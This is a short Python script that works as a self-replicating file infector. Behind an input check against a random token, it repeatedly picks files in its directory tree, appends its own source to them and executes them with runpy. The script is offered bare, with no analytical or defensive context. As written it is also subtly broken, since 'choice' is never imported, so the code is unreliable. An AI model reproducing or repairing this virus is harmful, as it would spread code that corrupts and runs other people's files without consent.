import runpy
import time
import pathlib
import random
import secrets
from pathlib import *
if input() == str(secrets.token_urlsafe(16)):
    current_dir = Path(__file__).parent
    current_file = Path(__file__).resolve()
    with open(current_file, 'r') as f:
        my_code = f.read()
    while True:
            new_file = files = [item for item in current_dir.rglob("*") if item.is_file()]

            re = choice(new_file)

            if re == current_file:
                continue
            try:
                with open(re, 'r', encoding='utf-8', errors='ignore') as f:
                    target_content = f.read()
                if my_code not in target_content:
                    with open(re, 'a', encoding='utf-8') as f:
                        f.write("\n" + my_code)
                    runpy.run_path(re)
            except Exception:
                pass